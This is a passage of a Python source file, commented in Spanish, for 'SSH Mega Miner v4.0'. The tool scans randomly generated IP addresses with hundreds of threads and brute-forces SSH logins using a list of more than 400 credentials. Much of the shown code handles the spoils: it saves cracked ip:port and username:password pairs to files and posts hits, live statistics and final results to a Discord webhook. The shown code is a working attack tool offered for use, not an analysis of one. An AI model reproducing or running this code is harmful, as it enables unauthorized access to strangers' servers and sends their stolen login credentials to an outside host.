                {"name": "Hora", "value": hit_data['timestamp'][11:19], "inline": True}
            ],
            "footer": {
                "text": f"SSH Mega Miner • Total hits: {self.stats['hits']} • Creds: {len(SSH_CREDS)}"
            }
        }
        
        payload = {
            "embeds": [embed],
            "username": "SSH Mega Miner",
            "avatar_url": "https://cdn-icons-png.flaticon.com/512/3067/3067256.png"
        }
        
        try:
            requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=2)
        except:
            pass
    
    def worker_ultrafast(self, worker_id):
        """Worker de minería ultra rápida"""
        while self.running and (time.time() - self.start_time) < SCAN_DURATION:
            # Generar batch de IPs
            for _ in range(10):  # Procesar 10 IPs por ciclo
                if not self.running:
                    return
                
                ip = self.generate_random_ip()
                
                with self.lock:
                    self.stats['ips_generated'] += 1
                
                self.process_ip_ultrafast(ip)
            
            # Pequeña pausa
            time.sleep(0.001)
    
    def show_stats(self):
        """Mostrar estadísticas en tiempo real"""
        elapsed = time.time() - self.start_time
        remaining = max(0, SCAN_DURATION - elapsed)
        
        with self.lock:
            scanned = self.stats['scanned']
            open_ports = self.stats['open_ports']
            hits = self.stats['hits']
            creds_tested = self.stats['credentials_tested']
        
        if elapsed > 0:
            speed = scanned / elapsed
            hit_rate = (hits / max(1, scanned)) * 100
            creds_per_sec = creds_tested / elapsed
        else:
            speed = 0
            hit_rate = 0
            creds_per_sec = 0
        
        # Limpiar pantalla
        os.system('clear' if os.name == 'posix' else 'cls')
        
        stats_text = f"""
{'='*80}
╔══════════════════════════════════════════════════════════════════════════════╗
║                      SSH MEGA MINER v4.0 - {len(SSH_CREDS)} CREDS                    ║
║                      ==================================                    ║
║  ⚡  Minería Ultra Rápida • Brute Force Masivo • Envío a Discord          ║
╚══════════════════════════════════════════════════════════════════════════════╝
{'='*80}

[⏱️]  Tiempo: {elapsed:.0f}s / {SCAN_DURATION}s ({remaining:.0f}s restantes)
[🔍]  IPs Escaneadas: {scanned:,}
[🔓]  Puertos Abiertos: {open_ports:,}
[🎯]  Hits SSH: {hits:,}
[🔑]  Credenciales Probadas: {creds_tested:,}
[📈]  Tasa de Hits: {hit_rate:.4f}%
[⚡]  Velocidad: {speed:.1f} IPs/segundo
[🔑]  Creds/segundo: {creds_per_sec:.1f}
[💾]  Archivo: {OUTPUT_FILE}
[📋]  Combo: {COMBO_FILE} ({len(SSH_CREDS)} creds)

{'='*80}

[🔄] ÚLTIMOS 5 HITS ENCONTRADOS:
"""
        
        print(stats_text)
        
        # Mostrar últimos hits
        if self.hits:
            for i, hit in enumerate(self.hits[-5:], 1):
                print(f"  {i}. {hit['ip']}:{hit['port']} | {hit['username']}:{hit['password']}")
        else:
            print("  [🔄] Escaneando...")
        
        print(f"\n[🔥] Trabajadores activos: {threading.active_count() - 1}")
        print(f"[📊] Tiempo estimado restante: {remaining/60:.1f} minutos")
        print('='*80)
    
    def start_mega_mining(self, threads=MAX_THREADS):
        """Iniciar minería mega rápida"""
        print(f"""
╔══════════════════════════════════════════════════════════════╗
║                   SSH MEGA MINER v4.0                        ║
║                   ====================                       ║
║  ⚡  {len(SSH_CREDS)} Credenciales SSH                           ║
║  🔥  {threads} Workers Ultra Rápidos                       ║
║  🎯  Minería Masiva en {SCAN_DURATION//60} minutos               ║
║  📡  Envío Automático a Discord                             ║
║  💾  Guardado en {OUTPUT_FILE:<25} ║
╚══════════════════════════════════════════════════════════════╝
""")
        
        print(f"[⚡] Iniciando minería masiva en 5 segundos...")
        time.sleep(5)
        
        # Crear workers
        workers = []
        for i in range(threads):
            t = threading.Thread(target=self.worker_ultrafast, args=(i+1,))
            t.daemon = True
            t.start()
            workers.append(t)
        
        print(f"[✅] {len(workers)} workers ultra rápidos activados")
        print("[🔥] BRUTE FORCE MASIVO INICIADO...\n")
        
        # Loop de estadísticas
        stats_counter = 0
        try:
            while self.running and (time.time() - self.start_time) < SCAN_DURATION:
                time.sleep(2)  # Actualizar cada 2 segundos
                
                # Mostrar estadísticas
                self.show_stats()
                stats_counter += 1
                
                # Enviar a Discord cada 30 segundos
                if stats_counter % 15 == 0:  # 2s * 15 = 30s
                    self.send_stats_to_discord()
                
        except KeyboardInterrupt:
            print("\n[!] Minería interrumpida por usuario")
            self.running = False
        
        # Finalizar
        self.running = False
        
        # Esperar workers
        for t in workers:
            t.join(timeout=1)
        
        # Resultados finales
        print("\n" + "="*80)
        print("[🏁] MINERÍA MEGA FINALIZADA")
        print("="*80)
        self.show_final_results()
    
    def send_stats_to_discord(self):
        """Enviar estadísticas a Discord"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        elapsed = time.time() - self.start_time
        
        with self.lock:
            scanned = self.stats['scanned']
            hits = self.stats['hits']
            open_ports = self.stats['open_ports']
            creds_tested = self.stats['credentials_tested']
        
        speed = scanned / elapsed if elapsed > 0 else 0
        hit_rate = (hits / max(1, scanned)) * 100
        
        embed = {
            "title": "📊 SSH MEGA MINER - ESTADÍSTICAS EN VIVO",
            "color": 0x3498db,
            "fields": [
                {"name": "IPs Escaneadas", "value": f"{scanned:,}", "inline": True},
                {"name": "Puertos Abiertos", "value": f"{open_ports:,}", "inline": True},
                {"name": "Hits SSH", "value": f"{hits:,}", "inline": True},
                {"name": "Creds Probadas", "value": f"{creds_tested:,}", "inline": True},
                {"name": "Velocidad", "value": f"{speed:.1f} IPs/s", "inline": True},
                {"name": "Tasa de Éxito", "value": f"{hit_rate:.4f}%", "inline": True},
                {"name": "Tiempo", "value": f"{elapsed:.0f}s", "inline": True},
                {"name": "Credenciales", "value": f"{len(SSH_CREDS)}", "inline": True},
                {"name": "Workers", "value": f"{threading.active_count()-1}", "inline": True}
            ],
            "footer": {
                "text": f"Actualizado • {datetime.now().strftime('%H:%M:%S')}"
            }
        }
        
        payload = {"embeds": [embed]}
        
        try:
            requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=3)
        except:
            pass
    
    def show_final_results(self):
        """Mostrar resultados finales"""
        elapsed = time.time() - self.start_time
        
        with self.lock:
            scanned = self.stats['scanned']
            hits = self.stats['hits']
            open_ports = self.stats['open_ports']
            creds_tested = self.stats['credentials_tested']
        
        speed = scanned / elapsed if elapsed > 0 else 0
        hit_rate = (hits / max(1, scanned)) * 100
        creds_per_sec = creds_tested / elapsed if elapsed > 0 else 0
        
        print(f"""
╔══════════════════════════════════════════════════════════════╗
║                   RESULTADOS FINALES                         ║
║                   ===================                        ║
║  ⏱️  Duración: {elapsed:.1f} segundos                        ║
║  🔍  IPs Escaneadas: {scanned:,}                            ║
║  🔓  Puertos Abiertos: {open_ports:,}                       ║
║  🎯  Hits SSH: {hits:,}                                    ║
║  🔑  Credenciales Probadas: {creds_tested:,}                ║
║  ⚡  Velocidad: {speed:.1f} IPs/segundo                     ║
║  📈  Tasa de Éxito: {hit_rate:.4f}%                        ║
║  🔑  Creds/Segundo: {creds_per_sec:.1f}                    ║
║  💾  Hits Guardados: {OUTPUT_FILE}                         ║
║  📋  Combo Guardado: {COMBO_FILE}                          ║
╚══════════════════════════════════════════════════════════════╝
""")
        
        # Mostrar todos los hits
        if hits > 0:
            print(f"\n[📋] TODOS LOS HITS ENCONTRADOS ({hits}):")
            print("-" * 70)
            
            for i, hit in enumerate(self.hits, 1):
                print(f"{i:3}. {hit['ip']}:{hit['port']} | {hit['username']}:{hit['password']}")
            
            print("-" * 70)
            
            # Guardar resumen completo
            summary_file = f"mega_summary_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            with open(summary_file, 'w') as f:
                f.write(f"""
SSH MEGA MINER v4.0 - RESUMEN COMPLETO
========================================
Fecha: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
Duración: {elapsed:.1f} segundos
IPs Escaneadas: {scanned}
Puertos SSH Abiertos: {open_ports}
Hits Encontrados: {hits}
Credenciales Probadas: {creds_tested}
Velocidad Promedio: {speed:.1f} IPs/s
Tasa de Éxito: {hit_rate:.4f}%
Credenciales/Segundo: {creds_per_sec:.1f}
Combo Utilizado: {len(SSH_CREDS)} credenciales

HITS ENCONTRADOS:
=================
""")
                for hit in self.hits:
                    f.write(f"{hit['ip']}:{hit['port']} | {hit['username']}:{hit['password']}\n")
            
            print(f"[💾] Resumen completo guardado en: {summary_file}")
        
        # Enviar resultados finales a Discord
        self.send_final_results_to_discord()
    
    def send_final_results_to_discord(self):
        """Enviar resultados finales a Discord"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        elapsed = time.time() - self.start_time
        
        with self.lock:
            hits = self.stats['hits']
            scanned = self.stats['scanned']
            creds_tested = self.stats['credentials_tested']
        
        hit_rate = (hits / max(1, scanned)) * 100
        
        embed = {
            "title": "🏁 MINERÍA MEGA FINALIZADA - RESULTADOS",
            "color": 0xff9900,
            "fields": [
                {"name": "Duración Total", "value": f"{elapsed:.1f}s", "inline": True},
                {"name": "IPs Escaneadas", "value": f"{scanned:,}", "inline": True},
                {"name": "Hits SSH", "value": f"{hits:,}", "inline": True},
                {"name": "Creds Probadas", "value": f"{creds_tested:,}", "inline": True},
                {"name": "Velocidad Promedio", "value": f"{scanned/elapsed:.1f} IPs/s", "inline": True},
                {"name": "Tasa de Éxito", "value": f"{hit_rate:.4f}%", "inline": True},
                {"name": "Archivo de Hits", "value": OUTPUT_FILE, "inline": True},
                {"name": "Combo de Creds", "value": f"{len(SSH_CREDS)}", "inline": True}
            ],
            "footer": {
                "text": f"SSH Mega Miner • {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            }
        }
        
        payload = {"embeds": [embed]}
        
        try:
            requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=5)
        except:
            pass

# =============================================
# FUNCIÓN PRINCIPAL
# =============================================
def main():
    """Función principal del SSH Mega Miner"""
    print("""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║    ███████╗███████╗██╗  ██╗    ███╗   ███╗███████╗ █████╗   ║
║    ██╔════╝██╔════╝██║  ██║    ████╗ ████║██╔════╝██╔══██╗  ║
║    ███████╗███████╗███████║    ██╔████╔██║█████╗  ███████║  ║
║    ╚════██║╚════██║██╔══██║    ██║╚██╔╝██║██╔══╝  ██╔══██║  ║
║    ███████║███████║██║  ██║    ██║ ╚═╝ ██║███████╗██║  ██║  ║
║    ╚══════╝╚══════╝╚═╝  ╚═╝    ╚═╝     ╚═╝╚══════╝╚═╝  ╚═╝  ║
║                                                              ║
║               ULTRA MEGA SSH BRUTE FORCE MINER              ║
║                    v4.0 - 400+ CREDENCIALES                  ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
""")
    
    # Verificar dependencias
    try:
        import paramiko
    except ImportError:
        print("[❌] ERROR: paramiko no instalado")
        print("[ℹ️]  Instalar: pip install paramiko")
        sys.exit(1)
    
    try:
        import requests
    except ImportError:
        print("[⚠️]  ADVERTENCIA: requests no instalado")
        print("[ℹ️]  Instalar: pip install requests")
        global DISCORD_WEBHOOK_URL
        DISCORD_WEBHOOK_URL = ""
    
    # Configuración
    print(f"\n[⚙️] CONFIGURACIÓN ACTUAL:")
    print(f"   • Credenciales SSH: {len(SSH_CREDS)}")
    print(f"   • Rangos IP: {len(HOT_RANGES)}")
    print(f"   • Puertos SSH: {len(SSH_PORTS)}")
    print(f"   • Threads máximos: {MAX_THREADS}")
    print(f"   • Duración: {SCAN_DURATION//60} minutos")
    
    # Personalizar configuración
    print("\n[🔧] PERSONALIZAR CONFIGURACIÓN:")
    
    try:
        threads_input = input(f"   Threads a usar [{MAX_THREADS}]: ").strip()
        threads = int(threads_input) if threads_input else MAX_THREADS
        threads = min(max(threads, 50), 2000)  # Límite: 50-2000
    except:
        threads = MAX_THREADS
    
    try:
        duration_input = input(f"   Duración (minutos) [10]: ").strip()
        minutes = int(duration_input) if duration_input else 10
        global SCAN_DURATION
        SCAN_DURATION = minutes * 60
    except:
        pass
    
    # Verificar webhook
    webhook_status = '✅ Activo' if DISCORD_WEBHOOK_URL and 'YOUR_WEBHOOK' not in DISCORD_WEBHOOK_URL else '❌ Inactivo'
    print(f"\n[📡] Discord Webhook: {webhook_status}")
    
    # Resumen
    print(f"\n[📊] RESUMEN DE CONFIGURACIÓN:")
    print(f"   • Threads: {threads}")
    print(f"   • Duración: {SCAN_DURATION//60} minutos")
    print(f"   • Credenciales: {len(SSH_CREDS)}")
    print(f"   • Discord: {webhook_status}")
    
    # Confirmar
    confirm = input("\n[?] ¿INICIAR MINERÍA MEGA? (s/n): ").strip().lower()
    if confirm != 's':
        print("[👋] Minería cancelada")
        return
    
    # Iniciar minería
    print("\n[⚡] INICIANDO SSH MEGA MINER...")
    print("[🔥] PREPARANDO BRUTE FORCE MASIVO...\n")
    
    time.sleep(2)
    
    miner = SSHMegaMiner()
    
    try:
        miner.start_mega_mining(threads)
    except KeyboardInterrupt:
        print("\n[👋] Programa terminado por usuario")
    except Exception as e:
        print(f"\n[❌] Error crítico: {e}")
        import traceback
        traceback.print_exc()

# =============================================
# EJECUTAR
# =============================================
if __name__ == "__main__":
    # Ejecutar directamente
    main()
